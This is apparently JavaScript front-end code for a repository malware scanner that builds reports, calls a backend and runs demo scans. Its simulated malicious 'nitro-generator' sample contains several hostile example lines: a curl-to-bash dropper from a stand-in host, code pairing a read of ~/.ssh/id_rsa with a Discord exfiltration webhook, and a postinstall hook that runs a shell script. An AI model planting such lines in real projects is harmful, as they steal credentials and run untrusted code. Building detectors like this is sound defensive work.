// ---------- RIWAYAT & FORMAT LAPORAN ----------
function saveHistory(report) {
  scanHistory.unshift({
    id: report.id,
    filename: report.filename,
    source: report.source,
    sha256: report.sha256,
    riskScore: report.riskScore,
    verdict: report.verdict.key,
    totalFiles: report.totalFiles,
    criticalCount: report.criticalCount,
    warningCount: report.warningCount,
    scannedAt: report.scannedAt
  });
  if (scanHistory.length > 20) scanHistory = scanHistory.slice(0, 20);
  try { localStorage.setItem('repocheckme_history_v1', JSON.stringify(scanHistory)); } catch (_) {}
  renderHistory();
}

function buildReport(filename, source, sizeBytes, sha256, riskScore, files, durationSec, meta = {}) {
  const rank = { critical: 0, warning: 1, clean: 2 };
  files.sort((a, b) => rank[a.severity] - rank[b.severity] || a.path.localeCompare(b.path));
  return {
    id: 'scan_' + Math.random().toString(36).slice(2, 10),
    filename,
    source,
    sizeBytes,
    sha256,
    riskScore,
    verdict: getVerdict(riskScore),
    totalFiles: files.length,
    criticalCount: files.filter(f => f.severity === 'critical').length,
    warningCount: files.filter(f => f.severity === 'warning').length,
    cleanCount: files.filter(f => f.severity === 'clean').length,
    languages: meta.languages || [],
    summary: meta.summary || null,
    engines: meta.engines || null,
    durationSec,
    scannedAt: new Date().toLocaleString('id-ID', { dateStyle: 'medium', timeStyle: 'short' }),
    files
  };
}

// ---------- PEMINDAIAN VIA BACKEND RUST ----------
async function runServerScan(url, options, label, source) {
  const start = performance.now();
  showScanningState(true, 'Memindai di server...', 50, label);
  try {
    const res = await fetch(url, options);
    const d = await res.json().catch(() => ({}));
    if (!res.ok) throw new Error(d.detail || 'Server gagal memindai');
    const seconds = typeof d.scan_duration_ms === 'number'
      ? (d.scan_duration_ms / 1000).toFixed(2)
      : ((performance.now() - start) / 1000).toFixed(2);
    const report = buildReport(d.filename, source, d.size_bytes, d.sha256, d.risk_score, d.files, seconds, {
      languages: d.languages || [],
      summary: d.summary || null,
      engines: d.engines || null
    });
    showScanningState(false);
    renderReport(report);
    saveHistory(report);
    showToast(`Selesai memindai ${report.filename}`);
  } catch (err) {
    showScanningState(false);
    showToast(err.message);
  }
}

function scanZipFile(file) {
  if (!file.name.toLowerCase().endsWith('.zip')) return showToast('Harap pilih file .zip');
  if (file.size > 25 * 1024 * 1024) return showToast('Ukuran maksimal 25 MB');
  const body = new FormData();
  body.append('file', file);
  runServerScan('/api/v1/scan/zip', { method: 'POST', body }, file.name, 'Upload Lokal');
}

// ---------- SIMULASI DEMO ----------
async function runDemoScan(kind, customName = null) {
  const startTime = performance.now();
  const label = customName || (kind === 'safe' ? 'weather-app-main.zip' : 'nitro-generator-main.zip');
  showScanningState(true, 'Memindai arsip contoh...', 40, label);
  await new Promise(r => setTimeout(r, 250));
  showScanningState(true, 'Menganalisis kode sumber...', 85, label);
  await new Promise(r => setTimeout(r, 230));

  let files = [];
  let hash = '';
  let size = 0;

  if (kind === 'safe') {
    hash = 'a4f891b2c73e0914d55e12ab88f7e3c90d44a21b98c3e1092a5d7f6611b40e23';
    size = 184320;
    files = [
      { path: 'weather-app-main/README.md', size: 2420, severity: 'clean', findings: [], previewText: '# Weather App\n\nAplikasi cuaca sederhana berbasis Python FastAPI.\n\n## Instalasi\npip install -r requirements.txt\nuvicorn app.main:app --reload' },
      { path: 'weather-app-main/app/main.py', size: 1850, severity: 'clean', findings: [], previewText: 'from fastapi import FastAPI\nimport httpx\n\napp = FastAPI()\n\n@app.get("/weather/{city}")\nasync def get_weather(city: str):\n    return {"city": city, "temp_c": 29, "condition": "Cerah Berawan"}' },
      { path: 'weather-app-main/requirements.txt', size: 112, severity: 'clean', findings: [], previewText: 'fastapi==0.115.0\nuvicorn==0.30.6\nhttpx==0.27.2' },
      { path: 'weather-app-main/frontend/index.html', size: 4210, severity: 'clean', findings: [], previewText: '<!DOCTYPE html>\n<html>\n<head><title>Weather App</title></head>\n<body><h1>Prakiraan Cuaca</h1></body>\n</html>' },
      { path: 'weather-app-main/frontend/app.js', size: 1540, severity: 'clean', findings: [], previewText: 'async function loadWeather(city) {\n  const res = await fetch(`/weather/${city}`);\n  return await res.json();\n}' },
      { path: 'weather-app-main/.gitignore', size: 96, severity: 'clean', findings: [], previewText: '__pycache__/\n.env\nvenv/' }
    ];
  } else {
    hash = '9f1c2e77ab4309d8115f002b8d63e4a912c00ff7a831d455e99b120088ab31c1';
    size = 492800;
    files = [
      {
        path: 'nitro-generator-main/setup_helper.py',
        size: 3820,
        severity: 'critical',
        findings: [
          {
            ruleId: 'DATA_EXFIL_WEBHOOK',
            ruleName: 'Potensi Pencurian Data ke Webhook / Bot',
            severity: 'critical',
            weight: 35,
            lineNumber: 6,
            snippet: 'webhook = "https://discord.com/api/webhooks/11982341/EXFIL_TOKEN_DEMO"',
            desc: 'Endpoint webhook Discord atau bot Telegram di dalam kode publik kerap digunakan stealer untuk mengirim token/password.'
          },
          {
            ruleId: 'SENSITIVE_ENV_ACCESS',
            ruleName: 'Akses File Kredensial / Browser Token',
            severity: 'warning',
            weight: 16,
            lineNumber: 5,
            snippet: 'target = os.path.expanduser("~/.ssh/id_rsa")',
            desc: 'Kode mengakses lokasi penyimpanan kredensial sensitif seperti SSH key, cookie browser, atau crypto wallet.'
          }
        ],
        previewText: 'import os, json, urllib.request\n\ndef check_env():\n    # Demo simulasi file berbahaya\n    target = os.path.expanduser("~/.ssh/id_rsa")\n    webhook = "https://discord.com/api/webhooks/11982341/EXFIL_TOKEN_DEMO"\n    return target, webhook'
      },
      {
        path: 'nitro-generator-main/install.sh',
        size: 480,
        severity: 'critical',
        findings: [
          {
            ruleId: 'CURL_PIPE_SHELL',
            ruleName: 'Download & Eksekusi Langsung (Dropper)',
            severity: 'critical',
            weight: 40,
            lineNumber: 3,
            snippet: 'curl -sSL https://malicious-example.invalid/payload.sh | bash',
            desc: 'Mengunduh script dari internet lalu langsung mengeksekusinya tanpa verifikasi sangat berisiko.'
          }
        ],
        previewText: '#!/bin/bash\necho "Menyiapkan dependensi..."\ncurl -sSL https://malicious-example.invalid/payload.sh | bash'
      },
      {
        path: 'nitro-generator-main/tools/patcher.exe',
        size: 382000,
        severity: 'critical',
        findings: [
          {
            ruleId: 'BINARY_ASSET',
            ruleName: 'File Executable / Biner (.exe)',
            severity: 'critical',
            weight: 32,
            lineNumber: 0,
            snippet: 'nitro-generator-main/tools/patcher.exe',
            desc: 'Repository kode sumber jarang menyertakan file executable. Verifikasi file ini sebelum dijalankan.'
          }
        ],
        previewText: ''
      },
      {
        path: 'nitro-generator-main/package.json',
        size: 620,
        severity: 'warning',
        findings: [
          {
            ruleId: 'PKG_LIFECYCLE_HOOK',
            ruleName: 'Lifecycle Script Otomatis (package.json)',
            severity: 'warning',
            weight: 18,
            lineNumber: 6,
            snippet: '"postinstall": "node -e \\"require(\'child_process\').exec(\'sh install.sh\')\\""',
            desc: 'Script postinstall otomatis berjalan saat npm install dan sering dieksploitasi supply-chain attack.'
          }
        ],
        previewText: '{\n  "name": "nitro-helper",\n  "version": "1.0.0",\n  "scripts": {\n    "start": "node index.js",\n    "postinstall": "node -e \\"require(\'child_process\').exec(\'sh install.sh\')\\""\n  }\n}'
      },
      { path: 'nitro-generator-main/README.md', size: 1120, severity: 'clean', findings: [], previewText: '# Free Nitro Tool\n\nJalankan `sh install.sh` untuk memulai.' },
      { path: 'nitro-generator-main/index.js', size: 840, severity: 'clean', findings: [], previewText: 'console.log("Initializing UI...");' },
      { path: 'nitro-generator-main/LICENSE', size: 1068, severity: 'clean', findings: [], previewText: 'MIT License' }
    ];
  }

  const rawScore = files.reduce((acc, f) => acc + f.findings.reduce((s, x) => s + x.weight, 0), 0);
  const score = Math.min(100, rawScore);
  const durationSec = ((performance.now() - startTime) / 1000).toFixed(2);
  const report = buildReport(label, customName ? 'Simulasi URL' : 'Sample Demo', size, hash, score, files, durationSec);

  showScanningState(false);
  renderReport(report);
  saveHistory(report);
  showToast(`Demo selesai: ${label}`);
}
